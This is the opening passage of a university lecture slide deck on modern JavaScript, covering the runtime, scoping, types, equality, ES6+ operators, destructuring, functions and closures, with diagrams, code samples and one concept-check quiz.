---
marp: true
theme: web-theme
_class: lead
paginate: true
html: true
header: 'Web Programming (Web) | Ch04 JavaScript'
footer: '[nlh·teach](https://nlhsueh.github.io/teach/) · [Web Programming (Web)](../../index.html) <span class="footer-nav-group"><a class="footer-ch-nav" href="slide03e_css.html" title="Previous Chapter: Ch03 CSS3" aria-label="Previous Chapter: Ch03 CSS3">‹</a><a class="footer-ch-nav" href="slide05e_framework.html" title="Next Chapter: Ch05 Frontend Frameworks" aria-label="Next Chapter: Ch05 Frontend Frameworks">›</a></span>'
---

# Ch04 Modern JavaScript (ES6+), DOM Manipulation & Event-Driven UI
### 現代 JavaScript (ES6+)、DOM 操作與事件驅動介面

Professor Nien-Lin Hsueh (薛念林 教授)
Department of Information Engineering and Computer Science, Feng Chia University

> This chapter builds core modern frontend engineering skills: from the JavaScript runtime, type system, closures, and prototypes through immutable functional pipelines, XSS-safe DOM rendering, and event delegation, culminating in the Event Loop, `Promise`/`async`, timeout-guarded `fetch()`, and client storage.

<!--
This chapter delivers a full-depth two-week university computer science lecture sequence (4 to 6 instructional hours) on modern client-side JavaScript, building directly upon semantic HTML5 (Ch02) and modern CSS3 layout engineering (Ch03). Aligned with ECMAScript 2015 (ES6) through ES2024 and the WHATWG DOM and HTML Living Standards, the deck progresses across seven structured sections: runtime and type semantics, functions/closures/modules/prototypes, immutable functional pipelines and modern web primitives, DOM security and safe rendering, event-driven architecture and rate limiting, asynchronous concurrency and storage boundaries, and synthesis via Lab 04 leading directly into Ch05 frontend frameworks.
-->

---
<!-- _class: outline-slide -->
<!-- header: 'Chapter Outline' -->

## Chapter Outline (Key Highlights)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Core Language, Objects & Immutable Data

- [**4.1 Runtime, Type System & ES6+ Core**](#3): V8 engine, `const`/`let`/TDZ, 7 primitives, strict `===`, `?.`/`??`, destructuring & spread
- [**4.2 Functions, Closures, Modules & Prototypes**](#11): Lexical `this`, closure capture, ES Modules, `class` prototypes, `Map`/`Set` & error chaining
- [**4.3 Functional Pipelines & Modern Primitives**](#19): `map`/`filter`/`reduce`, `.toSorted()`/`.with()`, `structuredClone()`, `Object.groupBy()`, `URLSearchParams` & `Intl`

</div>
<div class="card">

### Safe DOM, Events, Async & Hands-on Lab

- [**4.4 Deep DOM, Safe Rendering & Styling**](#26): Static `NodeList`, `<template>`/`replaceChildren()`, DOM XSS Lab, CSS custom properties & `<dialog>`
- [**4.5 Events, Forms & Performance**](#34): `AbortController`, 3-phase propagation lab, `O(1)` delegation, `FormData`, `CustomEvent`, Debounce & Throttle
- [**4.6 Async, Event Loop, Fetch & Storage**](#42): Event Loop visualizer, `Promise` combinators, parallel `async`/`await`, `AbortSignal.timeout()` & storage security
- [**4.7 Review, Lab 04 & Reference Answers**](#51): Code review debugging challenge, Study Sprint lab preview, AI review skill & 6 CCQ solutions

</div>
</div>
<div class="callout">
🎯 <strong>Core Engineering Theme (7 Interactive Labs + 6 CCQs):</strong> Modern vanilla JavaScript architecture rests on <strong>immutable data flow + XSS-safe DOM rendering + O(1) event delegation + timeout-guarded async I/O</strong>.
</div>
</div>

<!--
This 62-slide curriculum progresses systematically from engine-level memory and language semantics to browser DOM interfaces and non-blocking network concurrency. Sections 4.1 through 4.3 establish ECMAScript foundations, visual closure & prototype-chain diagrams, and immutable data transformations; Sections 4.4 through 4.6 explore browser host APIs reinforced by seven embedded interactive simulators (Pipeline, DOM State Sync, DOM XSS Defense, Event Propagation, Debounce/Throttle, Event Loop Step-Through, and Async Combinators). Section 4.7 synthesizes every concept into Lab 04's clean architecture and establishes the motivation for declarative frameworks in Chapter 05.
-->

---
<!-- _class: lead -->
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

# 4.1 Runtime, Type System & ES6+ Core
### JavaScript Engine Anatomy, Scoping, Types & Expressive Operators

> Understanding how the runtime allocates memory and evaluates types eliminates implicit coercion bugs from the ground up.

<!--
Section 4.1 (Slides 3 through 10) introduces the browser JavaScript execution environment (Heap, Call Stack, Web APIs, and module loading), then systematically analyzes block scoping and the Temporal Dead Zone (TDZ), the seven ECMAScript primitives versus object references, implicit type coercion and strict equality, ES2020/ES2021 null-safe and logical assignment operators, and destructuring/spread/rest syntax, concluding with CCQ 1.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 JavaScript Engine & Browser Runtime Anatomy

<div class="card-deck">
<div class="two-columns-64">
<div class="card" style="padding:14px 16px;">

### Browser Runtime Architecture (V8 / SpiderMonkey)

<div class="web-svg-box" style="padding:8px 10px;">
<svg viewBox="0 0 600 228" width="100%" role="img" aria-label="JavaScript Engine and Browser Host Runtime Diagram showing Memory Heap, Call Stack, Web APIs, and Event Loop Queues" style="max-height:232px;display:block;">
  <rect x="8" y="8" width="318" height="212" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="167" y="30" text-anchor="middle" font-size="14" font-weight="700" fill="#134e4a">JS Engine (V8 / SpiderMonkey / JSC)</text>
  <rect x="22" y="44" width="136" height="160" rx="8" fill="#ffffff" stroke="#0d9488" stroke-width="1.6"/>
  <text x="90" y="66" text-anchor="middle" font-size="13" font-weight="700" fill="#0f766e">Memory Heap</text>
  <rect x="34" y="80" width="112" height="30" rx="6" fill="#ccfbf1" stroke="#14b8a6"/>
  <text x="90" y="100" text-anchor="middle" font-size="11.5" fill="#134e4a">Objects / Arrays</text>
  <rect x="34" y="118" width="112" height="30" rx="6" fill="#ccfbf1" stroke="#14b8a6"/>
  <text x="90" y="138" text-anchor="middle" font-size="11.5" fill="#134e4a">Closures / Maps</text>
  <text x="90" y="182" text-anchor="middle" font-size="11" fill="#475569">Dynamic Alloc + GC</text>
  <rect x="174" y="44" width="138" height="160" rx="8" fill="#ffffff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="243" y="66" text-anchor="middle" font-size="13" font-weight="700" fill="#0369a1">Call Stack (LIFO)</text>
  <rect x="186" y="80" width="114" height="28" rx="5" fill="#e0f2fe" stroke="#0284c7"/>
  <text x="243" y="99" text-anchor="middle" font-size="11.5" font-weight="600" fill="#0c4a6e">formatTitle()</text>
  <rect x="186" y="114" width="114" height="28" rx="5" fill="#e0f2fe" stroke="#0284c7"/>
  <text x="243" y="133" text-anchor="middle" font-size="11.5" font-weight="600" fill="#0c4a6e">renderList()</text>
  <rect x="186" y="148" width="114" height="28" rx="5" fill="#bae6fd" stroke="#0284c7"/>
  <text x="243" y="167" text-anchor="middle" font-size="11.5" font-weight="700" fill="#0c4a6e">global / module</text>
  <text x="243" y="194" text-anchor="middle" font-size="11" fill="#475569">Single-Threaded Stack</text>
  <rect x="358" y="8" width="234" height="112" rx="10" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="475" y="30" text-anchor="middle" font-size="13.5" font-weight="700" fill="#92400e">Browser Web APIs (Host)</text>
  <text x="475" y="54" text-anchor="middle" font-size="12" fill="#78350f">DOM Tree · fetch() · Timers</text>
  <text x="475" y="76" text-anchor="middle" font-size="12" fill="#78350f">localStorage · URL · Crypto</text>
  <text x="475" y="102" text-anchor="middle" font-size="11" fill="#b45309">Async I/O offloaded to browser threads</text>
  <rect x="358" y="138" width="234" height="82" rx="10" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2"/>
  <text x="475" y="160" text-anchor="middle" font-size="13" font-weight="700" fill="#5b21b6">Event Loop &amp; Task Queues</text>
  <text x="475" y="182" text-anchor="middle" font-size="11.5" fill="#6d28d9">Microtask (Promise) drains first</text>
  <text x="475" y="202" text-anchor="middle" font-size="11.5" fill="#b45309">Macrotask (Timer / UI Event)</text>
  <g stroke="#334155" stroke-width="2" fill="none">
    <path d="M326 68 L356 68"/>
    <path d="M475 120 L475 136"/>
    <path d="M358 178 L326 178"/>
  </g>
</svg>
</div>

</div>
<div class="card">

### Script Loading Modes Compared

| Script Tag | Parsing Behavior | Scope & Execution Mode |
| :--- | :--- | :--- |
| `<script src="a.js">` | Blocks HTML parser ⚠️ | Shared global `window` |
| `<script defer ...>` | Parallel download; runs in order after parse | Shared global `window` |
| `<script async ...>` | Interrupts parse immediately on load | Execution order unguaranteed |
| `<script type="module">` | **Auto-deferred** after HTML parse ✅ | **Isolated module scope + Strict Mode** |

- **Modern Default**: Always bootstrap apps with `<script type="module" src="./app.js"></script>` to eliminate global namespace pollution.

</div>
</div>
<div class="callout">
💡 <strong>Language vs Host Separation:</strong> ECMAScript specifies syntax and core built-ins (<code>Array</code>, <code>Promise</code>, <code>Map</code>); <code>document</code>, <code>fetch</code>, and <code>setTimeout</code> are supplied by browser <strong>Web APIs</strong>.
</div>
</div>

<!--
A JavaScript runtime combines a language engine with a host environment. Engines such as V8 (Chrome/Edge), SpiderMonkey (Firefox), and JavaScriptCore (Safari) execute ECMAScript bytecode and JIT-compiled machine code across two primary memory structures: a garbage-collected Memory Heap storing objects and closure environments, and a single-threaded LIFO Call Stack tracking active execution frames. The browser host provides Web APIs (DOM, Fetch, Timers, Storage, Web Crypto) alongside the Event Loop that schedules asynchronous callbacks back onto the stack. Using <script type="module"> guarantees deferred non-blocking loading, strict mode enforcement, and private lexical module scope by default.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 `const` & `let` vs Legacy `var`: Block Scope, Hoisting & TDZ

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Declaration Semantics Comparison

| Dimension | `var` (Legacy, Avoid) | `let` | `const` (Default) |
| :--- | :---: | :---: | :---: |
| **Scope** | Function scope | Block `{ }` | Block `{ }` |
| **Hoisting** | Initialized `undefined` | Temporal Dead Zone | Temporal Dead Zone |
| **Redeclaration** | Allowed (unsafe) | `SyntaxError` | `SyntaxError` |
| **Reassignment** | Allowed | Allowed | Forbidden (binding) |
| **Global Property** | Attaches to `window` | Not on `window` | Not on `window` |

- **Temporal Dead Zone (TDZ)**: From block entry until the declaration statement executes, the binding exists uninitialized; accessing it throws `ReferenceError`.

</div>
<div class="card">

### TDZ & `const` Binding vs Object Mutation

```javascript
// 1. TDZ surfaces premature access immediately instead of silent undefined
{
  // console.log(rate); // ❌ ReferenceError (inside TDZ)
  const rate = 0.95;
}

// 2. const locks the variable binding, NOT nested object properties
const user = { name: 'Ada', score: 90 };
user.score = 95;       // ✅ Valid: mutates object in Heap
// user = {};          // ❌ TypeError: cannot reassign binding

// 3. Enforce shallow immutability with Object.freeze() when needed
const CONFIG = Object.freeze({ timeoutMs: 4000 });
// CONFIG.timeoutMs = 1000; // Throws TypeError in Strict Mode
```

</div>
</div>
<div class="callout">
💡 <strong>Engineering Discipline:</strong> Default to <code>const</code>; switch to <code>let</code> only when reassignment is explicitly required (such as loop counters). Never use <code>var</code> in modern codebases.
</div>
</div>

<!--
ES2015 introduced let and const to fix historic defects caused by var's function scoping and undefined-initialized hoisting. During a block's creation phase, the engine registers let and const bindings in the Lexical Environment but intentionally leaves them uninitialized until evaluation reaches their declaration statement; this span is the Temporal Dead Zone (TDZ), where any read or write throws a ReferenceError rather than silently producing undefined. Crucially, const enforces binding immutability rather than deep value immutability: object properties referenced by a const identifier remain mutable unless frozen with Object.freeze() or updated via immutable copy patterns.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 Dynamic Type System: 7 Primitives vs Reference `Object`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Seven ECMAScript Primitives

| Type | `typeof` Result | Characteristics & Example |
| :--- | :--- | :--- |
| `string` | `'string'` | Immutable UTF-16 sequence `'Web'` |
| `number` | `'number'` | IEEE 754 double (`NaN`, `Infinity`) |
| `bigint` | `'bigint'` | Arbitrary-precision integer `9007199254740993n` |
| `boolean` | `'boolean'` | `true` / `false` |
| `undefined` | `'undefined'` | Declared but unassigned value |
| `symbol` | `'symbol'` | Unique non-colliding key `Symbol('id')` |
| `null` | `'object'` ⚠️ | Intentional absence of object value |

- All primitives are **immutable** and copied **by value** on assignment or function call.

</div>
<div class="card">

### Reference `Object` & Type-Checking Quirks

```javascript
// 1. Classic 1995 legacy bug: typeof null === 'object'
typeof null;              // 'object' ⚠️ Never use typeof for null!
const isNull = x === null;

// 2. Arrays are objects; always verify via Array.isArray()
typeof [1, 2, 3];         // 'object'
Array.isArray([1, 2, 3]); // true ✅

// 3. Reference sharing: mutating an alias mutates the original object
const a = { count: 1 };
const b = a;
b.count = 2;
console.log(a.count);     // 2 (both point to same Heap record)

// 4. IEEE 754 floating-point precision hazard
0.1 + 0.2 === 0.3;        // false (0.30000000000000004)
```

</div>
</div>
<div class="callout">
⚠️ <strong>Type-Checking Rules:</strong> Test <code>null</code> with <code>x === null</code>, test arrays with <code>Array.isArray(x)</code>, and represent currency as integer minor units (cents) or <code>BigInt</code> to avoid binary float drift.
</div>
</div>

<!--
JavaScript is dynamically typed: runtime values carry types rather than variable declarations. ECMAScript defines seven primitive types (copied by value and strictly immutable) plus the Object reference type (encompassing plain objects, Arrays, Functions, Maps, Sets, Dates, and RegExps stored in the Heap). Three language quirks require constant vigilance: first, typeof null evaluates to 'object' due to a 1995 type-tag encoding artifact preserved forever for backward compatibility; second, number uses IEEE 754 64-bit floating-point arithmetic with a maximum safe integer of 2^53 - 1 (requiring BigInt beyond that bound); third, typeof cannot distinguish Arrays from plain Objects, making Array.isArray() mandatory.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 Type Coercion, Truthy/Falsy & Strict Equality (`===`)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### The Only 8 Falsy Values (Everything Else Is Truthy!)

- **8 Falsy Values**: `false`, `0`, `-0`, `0n`, `""` (empty string), `null`, `undefined`, `NaN`.
- **Common Surprises (All Truthy ✅)**:
  - Empty array `[]` and empty object `{}`
  - Non-empty strings `"0"`, `"false"`, and `" "`

```javascript
// ⚠️ Loose equality == triggers error-prone implicit coercion
0 == false;        // true  (boolean coerced to 0)
'' == 0;           // true  (empty string coerced to 0)
'0' == false;      // true  (both sides coerced to 0)
[] == ![];         // true  ([] -> '' -> 0, ![] -> false -> 0)
null == undefined; // true  (special legacy exception)
```

</div>
<div class="card">

### Strict Equality `===`, `Object.is()` & `Number.isNaN()`

```javascript
// ✅ Strict equality === rejects cross-type matches immediately
0 === false;             // false
'' === 0;                // false
null === undefined;      // false

// ⚠️ NaN is not equal to anything, including itself
NaN === NaN;             // false
isNaN('hello');          // true  ⚠️ Global isNaN coerces to Number!
Number.isNaN('hello');   // false ✅ Strict check without coercion
Number.isNaN(NaN);       // true  ✅

// ✅ Object.is(): SameValue algorithm (used by React state diffing)
Object.is(NaN, NaN);     // true
Object.is(+0, -0);       // false (=== treats them as true)
```

</div>
</div>
<div class="callout">
🛡️ <strong>Comparison Golden Rule:</strong> Always use <code>===</code> and <code>!==</code>; always validate <code>NaN</code> via <code>Number.isNaN()</code>; reach for <code>Object.is()</code> when exact <code>NaN</code> or signed-zero semantics matter.
</div>
</div>

<!--
Loose equality (==) executes the ECMAScript Abstract Equality Comparison algorithm, invoking recursive ToNumber and ToPrimitive coercions that break transitivity ('0' == 0 and 0 == '' are true, yet '0' == '' is false). Strict equality (===) eliminates implicit coercions completely. Developers must also avoid the legacy global isNaN(x) function, which coerces non-numeric strings before testing and incorrectly flags isNaN('hello') as true; ES6 Number.isNaN(x) tests exclusively for the actual NaN numeric value. Finally, Object.is() implements the specification's SameValue check, resolving the two IEEE 754 edge cases where === diverges from identity (NaN and -0/+0).
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 Modern Operators: Templates, `?.`, `??` & Logical Assignment

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Template Literals, Optional Chaining (`?.`) & Nullish (`??`)

```javascript
const user = { profile: { name: 'Ada' }, retries: 0, note: '' };

// 1. Template literals: multiline strings & expression interpolation
const msg = `Hi ${user.profile.name}, left: ${3 - user.retries}`;

// 2. Optional chaining (?.): short-circuits to undefined safely
const city = user.address?.city;     // undefined (no TypeError)
const firstTag = user.tags?.[0];     // Safe bracket access
const result = user.onSave?.();      // Safe optional invocation

// 3. Nullish coalescing (??) vs OR (||): avoids the 0 / '' bug!
const r1 = user.retries || 3;        // 3 ⚠️ Overwrites valid 0!
const r2 = user.retries ?? 3;        // 0 ✅ Triggers only on null/undef
const n2 = user.note ?? 'No note';   // '' ✅ Preserves empty string
```

</div>
<div class="card">

### ES2021 Logical Assignment (`??=`, `||=`, `&&=`)

| Operator | Short-Circuit Equivalent | Typical Production Use |
| :--- | :--- | :--- |
| `a ??= b` | `a ?? (a = b)` | Populate missing `null`/`undefined` defaults |
| `a ||= b` | `a \|\| (a = b)` | Replace empty strings or falsy fallbacks |
| `a &&= b` | `a && (a = b)` | Transform a value only when truthy |

```javascript
function normalizeOptions(opts) {
  opts.timeout ??= 4000;      // Keeps 0; fills only null/undefined
  opts.label ||= 'Default';   // Replaces '' with 'Default'
  opts.tag &&= opts.tag.trim(); // Trims only when tag is present
  return opts;
}
```

</div>
</div>
<div class="callout">
⚠️ <strong>High-Frequency Bug Prevention:</strong> Whenever <code>0</code>, <code>false</code>, or <code>''</code> is valid domain data (page index, discount, retry count), always use <code>??</code> / <code>??=</code> instead of <code>||</code>.
</div>
</div>

<!--
ES2020 introduced Optional Chaining (?.) and Nullish Coalescing (??) to eliminate verbose defensive guard chains while preserving valid falsy values. Optional chaining supports property access (?.), computed indexing (?.[]), and method invocation (?.()), short-circuiting immediately without evaluating trailing expressions when encountering null or undefined. Nullish coalescing checks strictly for null or undefined, resolving a notorious class of bugs where logical OR (||) overwrote legitimate 0, false, or empty-string settings. ES2021 logical assignment operators (??=, ||=, &&=) extend these semantics with short-circuit assignment that skips invoking setters when no update is needed.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## 4.1 Destructuring, Spread (`...`) & Rest Parameters

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Object & Array Destructuring (Defaults & Aliasing)

```javascript
const task = {
  id: 't-101',
  title: 'ES6 Refactor',
  meta: { priority: 5 },
};

// 1. Object destructuring: rename alias + default + nested extract
const {
  title: taskName,
  status = 'todo',
  meta: { priority } = {},
} = task;

// 2. Array destructuring: head/skip & zero-temp variable swap
const [first, , third = 'none'] = ['es6', 'dom'];
let left = 1, right = 2;
[left, right] = [right, left];
```

</div>
<div class="card">

### Spread (`...`) & Rest Parameters

```javascript
// 1. Spread: shallow clone & immutable property override / merge
const nextTask = { ...task, status: 'done' };
const allTopics = ['html', ...['css', 'js'], 'react'];

// 2. Rest properties: omit fields immutably without `delete`
const { id, ...payloadWithoutId } = task;

// 3. Rest parameters: genuine Array replacing legacy `arguments`
function sumScores(bonus, ...scores) {
  return bonus + scores.reduce((acc, s) => acc + s, 0);
}
sumScores(5, 80, 90, 85); // 260
```

- **Shallow Copy Caution**: `{ ...task }` copies only top-level keys; `nextTask.meta === task.meta` still shares the nested object reference!

</div>
</div>
<div class="callout">
💡 <strong>Clean API Signature Tip:</strong> When a function needs 3+ options, destructure a single options object with defaults: <code>function createTask({ title, priority = 3 } = {})</code>.
</div>
</div>

<!--
Destructuring assignment and spread/rest syntax streamline data extraction and immutable updates across modern JavaScript codebases. Object destructuring matches keys by name, supports renaming aliases, and evaluates default expressions strictly when the extracted property is undefined (not null). Spread syntax constructs shallow copies of objects and arrays cleanly, making single-level immutable state updates concise while requiring structuredClone() whenever nested references must be isolated. Rest parameters collect trailing function arguments into a true Array instance with full prototype methods, superseding the legacy array-like arguments object unavailable inside arrow functions.
-->

---
<!-- header: '4.1 Runtime, Types & ES6+ Core' -->

## Concept Check Question (CCQ 1)

<div class="ccq-columns">
<div class="ccq-text">

Inspect the ES6+ snippet below. Which statement accurately describes the console output and runtime semantics?

```javascript
const cfg = { retries: 0, label: '' };
const a = cfg.retries || 3;
const b = cfg.retries ?? 3;
const c = typeof null === 'object';
const d = (0 == false) && (0 === false);
console.log(a, b, c, d);
```

- **A.** Logs `0 0 false false` because both `||` and `??` preserve numeric `0`, and `typeof null` returns `'null'`.
- **B.** Logs `3 0 false true` because `typeof null` returns `'null'` while strict equality `0 === false` evaluates to `true`.
- **C.** Logs `3 0 true false` because `||` treats `0` as falsy, `??` preserves `0`, `typeof null` is `'object'`, and `===` rejects type mismatch.
- **D.** Throws a `ReferenceError` at runtime because properties on an object declared with `const` cannot be accessed via dot notation.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🧠</div>
<strong>CCQ 1</strong><br>
<code>||</code> vs <code>??</code><br>
<code>typeof null</code><br>
Strict Equality <code>===</code>
</div>
</div>
</div>

<!--
This concept check synthesizes four high-frequency language pitfalls from Section 4.1: (1) cfg.retries is numeric 0, which logical OR (||) treats as falsy, yielding fallback 3 (a === 3); (2) nullish coalescing (??) falls back only for null or undefined, preserving 0 (b === 0); (3) due to JavaScript's historic type-tag quirk, typeof null always returns 'object' (c === true); (4) loose equality 0 == false coerces to true, whereas strict equality 0 === false evaluates to false, making their logical AND false (d === false). The combined output is 3 0 true false. Correct answer: C.
-->

---
<!-- _class: lead -->
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

# 4.2 Functions, Closures, Modules & Prototypes
### First-Class Functions, Lexical Closures, ESM, `class` & Collections

> Mastering lexical closures, static ES Modules, prototype delegation, and `Map`/`Set` unlocks scalable application architecture.

<!--
Section 4.2 (Slides 11 through 18) explores JavaScript's functional and object-oriented mechanics: function forms and lexical versus dynamic this binding, closure environment retention and the classic loop scoping bug, static ES Modules and tree-shaking, prototype chain lookup with modern class private fields, Map and Set collections versus plain objects and arrays, and structured error handling with ES2022 Error cause chaining, concluding with CCQ 2.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Functions in Depth: Declarations, Arrow Functions & Lexical `this`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Three Function Forms Compared

| Syntax Form | Hoisting | Own `this` | Constructible (`new`) |
| :--- | :---: | :---: | :---: |
| `function f() {}` | Fully hoisted | Dynamic (call-site) | ✅ Yes |
| `const f = function() {}` | In TDZ | Dynamic (call-site) | ✅ Yes |
| `const f = () => {}` | In TDZ | **Lexical (enclosing)** | ❌ No |

- **Default Parameters**: Evaluated lazily only when an argument is `undefined`, and may reference earlier parameters (`function pad(s, len = s.length + 2)`).
- **First-Class Functions**: Functions are Heap objects—assignable to variables, passed as callbacks, and returned from factories.

</div>
<div class="card">

### Lexical `this` vs Dynamic `this` in Practice

```javascript
class Timer {
  constructor() { this.seconds = 0; }
  start() {
    // ✅ Arrow inherits lexical `this` from enclosing start()
    setInterval(() => { this.seconds += 1; }, 1000);
  }
}

// ⚠️ Anti-pattern: arrow method loses object `this`
const counter = {
  count: 0,
  badInc: () => { this.count += 1; }, // undefined!
  inc() { this.count += 1; },         // ✅ binds counter
};
const makeTask = (id) => ({ id, done: false });
```

</div>
</div>
<div class="callout">
🎯 <strong>Rule of Thumb:</strong> Use <strong>arrow functions</strong> for callbacks (<code>map</code>, <code>setTimeout</code>, nested handlers) to preserve lexical <code>this</code>; use standard method shorthand when dynamic receiver <code>this</code> is required.
</div>
</div>

<!--
Standard JavaScript functions resolve this dynamically according to the call site (new invocation, explicit call/apply/bind, object method receiver, or undefined in strict mode), frequently causing context loss inside asynchronous callbacks. Arrow functions do not create their own this or arguments bindings; instead, they capture this lexically from their surrounding scope at definition time. This makes arrow functions ideal for callbacks and array pipelines, while standard method definitions remain essential for object methods and class prototypes that depend on the calling receiver.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Lexical Scope & Closures: State Encapsulation & Loop Pitfalls

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### How Closures Retain Outer Lexical Environments

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 470 175" width="100%" role="img" aria-label="Closure memory retention diagram showing inner function referencing outer count variable in Heap via [[Environment]]" style="max-height:175px;display:block;">
  <rect x="10" y="12" width="215" height="150" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="117" y="34" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">Outer Lexical Env (Heap)</text>
  <rect x="26" y="48" width="183" height="44" rx="7" fill="#ffffff" stroke="#14b8a6" stroke-width="1.5"/>
  <text x="117" y="68" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0f766e">let count = 0</text>
  <text x="117" y="84" text-anchor="middle" font-size="11" fill="#475569">Private state (hidden outside)</text>
  <text x="117" y="120" text-anchor="middle" font-size="11.5" fill="#0f766e">createCounter() popped off</text>
  <text x="117" y="138" text-anchor="middle" font-size="11.5" fill="#0f766e">Call Stack, yet stays alive!</text>
  <rect x="265" y="32" width="195" height="110" rx="10" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="362" y="56" text-anchor="middle" font-size="13" font-weight="700" fill="#0c4a6e">Returned Closure fn</text>
  <text x="362" y="80" text-anchor="middle" font-size="12" fill="#1e293b">() =&gt; ++count</text>
  <rect x="281" y="94" width="163" height="34" rx="6" fill="#dbeafe" stroke="#2563eb"/>
  <text x="362" y="115" text-anchor="middle" font-size="11.5" font-weight="700" fill="#1e40af">[[Environment]] Pointer</text>
  <path d="M281 111 C250 111 248 70 212 70" stroke="#2563eb" stroke-width="2.2" fill="none"/>
  <polygon points="210,70 218,65 218,75" fill="#2563eb"/>
</svg>
</div>

- **Closure Definition**: A function bundled with a live reference to its surrounding **Lexical Environment**, allowing private state persistence after the outer function returns.

</div>
<div class="card">

### Private Counter Factory & Classic `for` Loop Bug

```javascript
// 1. Closure factory encapsulating private per-instance state
function createCounter(start = 0) {
  let count = start;
  return () => ++count;
}
const c1 = createCounter();
c1(); // 1
c1(); // 2 (a separate createCounter() starts fresh at 1)

// 2. Classic pitfall: `var` shares 1 binding vs `let` per-iteration binding
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log('var:', i), 0); // Logs 3, 3, 3 ❌
}
for (let j = 0; j < 3; j++) {
  setTimeout(() => console.log('let:', j), 0); // Logs 0, 1, 2 ✅
}
```

</div>
</div>
<div class="callout">
💡 <strong>Real-World Power:</strong> Closures power <code>debounce</code>/<code>throttle</code> wrappers, private module state, memoization caches, and React Hooks under the hood.
</div>
</div>

<!--
A closure is the natural consequence of lexical scoping combined with first-class functions: every function stores an internal [[Environment]] slot referencing the Lexical Environment active when it was created. Even after createCounter() finishes and its Call Stack frame pops, the Heap-allocated environment record holding count remains reachable through the returned closure and is exempt from garbage collection. In the classic loop-with-timer contrast, var i creates a single shared binding that reaches 3 before any timer runs, whereas ES6 specifies that for (let j = 0; ...) allocates a fresh per-iteration lexical binding, allowing each callback closure to capture its own iteration value cleanly.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Visual Anatomy: Closure Heap Capture & `[[Prototype]]` Chain

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### Closure `[[Environment]]` Heap Capture Diagram

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 218" width="100%" role="img" aria-label="Closure heap environment capture diagram" style="max-height:220px;display:block;">
  <rect x="10" y="10" width="204" height="82" rx="8" fill="#fef2f2" stroke="#dc2626" stroke-width="1.6" stroke-dasharray="5,3"/>
  <text x="112" y="30" text-anchor="middle" font-size="12.5" font-weight="700" fill="#991b1b">Call Stack (Popped on return)</text>
  <rect x="26" y="42" width="172" height="36" rx="6" fill="#ffffff" stroke="#fca5a5"/>
  <text x="112" y="65" text-anchor="middle" font-size="11.5" fill="#7f1d1d">createCounter() frame freed</text>
  <rect x="234" y="10" width="216" height="196" rx="8" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="342" y="30" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">Memory Heap (Stays Alive)</text>
  <rect x="250" y="44" width="184" height="58" rx="6" fill="#ccfbf1" stroke="#0d9488"/>
  <text x="342" y="64" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">Lexical Environment</text>
  <text x="342" y="86" text-anchor="middle" font-size="12" font-family="Fira Code, monospace" fill="#0f766e">count: 0 ➔ 1 ➔ 2</text>
  <rect x="250" y="128" width="184" height="62" rx="6" fill="#ffffff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="342" y="149" text-anchor="middle" font-size="12" font-weight="700" fill="#0369a1">inc() Function Instance</text>
  <text x="342" y="171" text-anchor="middle" font-size="11" font-family="Fira Code, monospace" fill="#334155">[[Environment]] ⬆</text>
  <path d="M342 128 L342 106" stroke="#0284c7" stroke-width="2.2" fill="none"/>
  <polygon points="342,102 337,110 347,110" fill="#0284c7"/>
  <rect x="10" y="128" width="204" height="78" rx="8" fill="#fffbeb" stroke="#d97706" stroke-width="1.6"/>
  <text x="112" y="150" text-anchor="middle" font-size="12" font-weight="700" fill="#92400e">const inc = createCounter()</text>
  <text x="112" y="172" text-anchor="middle" font-size="11.5" fill="#78350f">Outside code cannot touch count</text>
  <text x="112" y="191" text-anchor="middle" font-size="11.5" font-weight="700" fill="#0f766e">Only inc() mutates it safely</text>
  <path d="M214 160 L246 160" stroke="#d97706" stroke-width="2" fill="none"/>
  <polygon points="250,160 242,155 242,165" fill="#d97706"/>
</svg>
</div>

</div>
<div class="card" style="padding:14px 16px;">

### Prototype Lookup Chain (`[[Prototype]]`) Diagram

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 218" width="100%" role="img" aria-label="Prototype chain lookup diagram" style="max-height:220px;display:block;">
  <rect x="20" y="14" width="420" height="44" rx="7" fill="#ccfbf1" stroke="#0d9488" stroke-width="2"/>
  <text x="230" y="34" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">task instance: own { id: 1, title: 'Ch04' }</text>
